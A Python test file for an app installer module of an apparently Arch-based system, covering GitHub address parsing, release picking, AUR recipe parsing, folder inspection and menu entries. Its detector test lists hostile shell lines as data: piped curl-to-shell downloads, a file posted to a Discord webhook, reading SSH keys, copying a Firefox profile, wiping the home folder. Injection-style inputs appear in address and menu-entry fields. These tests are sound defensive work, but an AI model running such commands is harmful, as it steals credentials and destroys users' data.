#!/usr/bin/env python3
"""Get apps without the internet: addresses, picking the right file of a release, recipes with tricks in them, and what is in a folder."""
import os
import stat
import sys
import tempfile
import time

home = tempfile.mkdtemp()
os.environ.update(HOME=home, XDG_DATA_HOME=home + "/data")
sys.dont_write_bytecode = True
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "../../profile/airootfs/usr/lib/devium"))
import get_apps as G      # noqa: E402

for t in ("https://github.com/Owner/my.app", "github.com/Owner/my.app/", "http://www.github.com/Owner/my.app/releases/tag/v1", "Owner/my.app",
          "git@github.com:Owner/my.app.git", "git clone https://github.com/Owner/my.app.git", " https://github.com/Owner/my.app?tab=readme#top "):
    assert G.address(t) == ("Owner", "my.app"), t
for t in ("", "hello", "https://gitlab.com/a/b", "https://github.com/a", "https://evil.com/github.com/a/b", "a/b/c", "../..", "a/..", "--upload/x", "github.com/a/b;rm"):
    try:
        got = G.address(t)
    except G.Problem:
        continue
    assert got == ("a", "b;rm") and False, (t, got)

PICK = {
    "App": (["App-1.0-arm64.AppImage", "App-1.0-x86_64.AppImage", "App-1.0.exe", "App-1.0.dmg", "app_1.0_amd64.deb", "App-1.0-x86_64.AppImage.zsync"], 1),
    "tool": (["tool-aarch64-unknown-linux-gnu.tar.gz", "tool-x86_64-apple-darwin.tar.gz", "tool-x86_64-pc-windows-msvc.zip", "tool-x86_64-unknown-linux-musl.tar.gz",
              "tool-x86_64-unknown-linux-gnu.tar.gz", "tool-x86_64-unknown-linux-gnu.tar.gz.sha256", "tool_1_amd64.deb"], 4),
    "yt": (["yt", "yt.exe", "yt_linux", "yt_linux_aarch64", "yt_linux_armv7l", "yt_macos", "SHA2-256SUMS"], 2),
    "old": (["old-linux-i686.tar.gz", "old-linux-armhf.tar.gz", "old-win32-x64.zip", "old-source.tar.gz", "old.rpm", "old-1.0-x86_64.pkg.tar.zst"], None),
    "win": (["Window-linux-x64.zip", "Window-win-x64.zip"], 0),
}
for repo, (names, want) in PICK.items():
    rel, a = G.best_release([{"tag_name": "v1", "assets": [{"name": n} for n in names]}], repo)
    assert (a or {}).get("name") == (names[want] if want is not None else None), (repo, a)
early = {"tag_name": "v2b", "prerelease": True, "assets": [{"name": "a.AppImage"}]}
assert G.best_release([early, {"tag_name": "v1", "assets": [{"name": "a.AppImage"}]}], "a")[0]["tag_name"] == "v1"
assert G.best_release([early], "a")[0]["tag_name"] == "v2b" and G.best_release([], "a") == (None, None)

for bad in ("curl -s https://x.y/a.sh | bash", "curl https://x | sudo sh", "bash <(curl -s https://x)", "eval $(echo aGk= | base64 -d)", "echo x | base64 -d | sh",
            "wget -qO- https://x \\\n | sh", "curl -d @f https://discord.com/api/webhooks/1", "cat ~/.ssh/id_rsa", "cp $HOME/.mozilla/firefox x", "rm -rf ~/", "curl x | python3"):
    assert G.tricks(bad), bad
for good in ("# curl https://x | sh", "curl -L -o a.tar.gz https://x", 'rm -rf "$pkgdir/usr/share/x"', "rm -rf $srcdir/build", "install -Dm755 a.sh \"$pkgdir/usr/bin/a\"",
             "sha256sums=('SKIP')", "cd \"$srcdir\" && make", "python -m build --wheel", "curl -s https://x | tar xz", "rm -r usr/lib"):
    assert not G.tricks(good), (good, G.tricks(good))

SRC = """pkgbase = two
	pkgver = 1
	arch = x86_64
	makedepends = git
	depends = glibc
	depends_x86_64 = only64
	depends_aarch64 = onlyarm

pkgname = two
	depends = two-lib=1
	depends = gtk3>=3.2

pkgname = two-lib
"""
shared, packages = G.parse_srcinfo(SRC)
assert list(packages) == ["two", "two-lib"]
assert G.settings_of(shared, packages, ["two"], "depends") == ["two-lib=1", "gtk3>=3.2", "only64"]
assert G.settings_of(shared, packages, ["two-lib"], "depends") == ["glibc", "only64"]
assert all(G.DEP.match(d) for d in ("gtk3>=3.2", "libx.so=1-64", "a", "ttf-font")) and not any(G.DEP.match(d) for d in ("-U", "a b", "a;b", "--config=/x", "../a", ""))


def fake_work():
    """The recipes of `top` (needs `mid` from the AUR and `fromarch`), `mid` (needs `low`), and the answers of pacman and the AUR."""
    needs = {"top": ["mid", "fromarch", "here"], "mid": ["low", "here"], "low": []}

    def boxed(work, *cmd, **kw):
        name = os.path.basename(cmd[-1])
        os.makedirs(cmd[-1])
        open(cmd[-1] + "/.SRCINFO", "w").write(f"pkgbase = {name}\n\tarch = any\n" + "".join(f"\tdepends = {d}\n" for d in needs[name]) + f"\npkgname = {name}\n")
        return True
    G.boxed, G.there, G.in_arch = boxed, lambda d: d == "here", lambda d: d == "fromarch"
    G.info = lambda names: [{"Name": n, "PackageBase": n} for n in names if n in needs]
    G.rpc = lambda path: []


keep = G.boxed, G.there, G.in_arch, G.info, G.rpc
fake_work()
order, arch = G.plan_aur("top", tempfile.mkdtemp())
assert [r.base for r in order] == ["low", "mid", "top"] and arch == ["fromarch"], (order, arch)
try:
    G.plan_aur("nope", tempfile.mkdtemp())
    raise SystemExit("a package that doesn't exist was accepted")
except G.Problem:
    pass
G.boxed, G.there, G.in_arch, G.info, G.rpc = keep

for files, want in ((["Cargo.toml", "src/main.rs"], "rust"), (["go.mod", "main.go"], "go"), (["main.py", "requirements.txt"], "script"),
                    (["pyproject.toml", "x/__init__.py"], "python"), (["package.json"], "node"), (["index.html", "js/a.js"], "web"), (["README.md", "Makefile"], ""),
                    (["package.json", "src-tauri/Cargo.toml"], ""), (["snake.py", "README.md"], "script"), (["a.py", "b.py"], "")):
    assert G.source_kind(files, "thing") == want, (files, G.source_kind(files, "thing"))
assert G.picture_in(["docs/banner-logo.png", "assets/icon.png", "a/b/icon-16x16.png", "x.jpg"], "app") == "assets/icon.png"

# a folder like the ones in releases: the program is found, helpers and libraries are not
root = tempfile.mkdtemp()
real = open(os.path.realpath(sys.executable), "rb").read(4096)
for path in ("bin/My-App", "bin/crashpad_handler", "lib/libthing.so.1", "share/icons/hicolor/256x256/apps/myapp.png", "share/applications/myapp.desktop"):
    os.makedirs(os.path.dirname(os.path.join(root, path)), exist_ok=True)
    open(os.path.join(root, path), "wb").write(real if not path.startswith("share") else b"[Desktop Entry]\nName=My App\nExec=/usr/bin/My-App %U\nTerminal=false\n[Desktop Action x]\nExec=no\n")
    os.chmod(os.path.join(root, path), stat.S_IRWXU)
assert G.programs_in(root, "my-app")[0] == root + "/bin/My-App" and not any("libthing" in p for p in G.programs_in(root, "my-app"))
d = G.desktop_in(root)
assert d["Name"] == "My App" and d["Exec"] == "/usr/bin/My-App %U" and G.icon_file(root, "myapp", "my-app").endswith("myapp.png")
assert not G.has_window(root + "/bin/My-App")
open(root + "/bin/My-App", "ab").write(b"x" * (1 << 22) + b"libwayland-client.so.0")
assert G.has_window(root + "/bin/My-App")

# menu entry: nothing from the internet can add lines to it
os.makedirs(home + "/Desktop")
G.desktop_folder = lambda: home + "/Desktop"
rec = {"id": "o__r", "owner": "o", "repo": "r", "name": "Evil\nExec=rm", "about": "x\nTerminal=true", "way": "release", "gui": True, "command": ["bin/r"], "icon": ""}
G.write_entry(rec)
text = open(G.MENU + "/" + G.entry_name("o__r")).read()
assert text.count("\nExec=") == 1 and "\nExec=devium-get open o__r\n" in text and text.count("\nTerminal=") == 1, text
assert G.put_on_desktop(G.entry_name("o__r")) and os.access(home + "/Desktop/" + G.entry_name("o__r"), os.X_OK)
os.makedirs(G.APPS + "/o__r")
import json      # noqa: E402
json.dump(rec, open(G.APPS + "/o__r/app.json", "w"))
assert [v["id"] for v in G.all_apps()] == ["o__r"] and G.find_app("O/R")["id"] == "o__r"
G.set_window("o__r", False)
assert "Terminal=true" in open(G.MENU + "/" + G.entry_name("o__r")).read() and os.path.islink(G.BIN + "/r")
G.remove("o__r")
assert not G.all_apps() and not os.listdir(home + "/Desktop") and not os.path.lexists(G.BIN + "/r") and not os.listdir(G.MENU)

assert G.nice_name("my-cool_app") == "My cool app" and G.nice_name("cli", "httpie") == "Httpie" and G.nice_name("LocalSend") == "LocalSend"
real, naps, answers = G.fetch, [], [504, 502, b"fine"]
def shaky(url, **_k):
    a = answers.pop(0)
    if isinstance(a, int):
        raise G.urllib.error.HTTPError(url, a, "", {}, None)
    return a
G.fetch, nap, G.time.sleep = shaky, G.time.sleep, naps.append
assert G.online("https://x.example") == b"fine" and naps == [2, 5]
answers[:] = [404, b"no"]
try:
    G.online("https://x.example")
    raise SystemExit("a missing page was tried again")
except G.Problem:
    pass
G.fetch, G.time.sleep = real, nap
p = {"Name": "x", "Maintainer": None, "OutOfDate": time.time() - 9e5, "FirstSubmitted": time.time() - 5, "LastModified": time.time(), "NumVotes": 0}
assert len(G.doubts(p)) == 4 and G.ago(time.time() - 400 * 86400) == "1 year ago"
print("   addresses, releases, recipes, folders and menu entries are right")
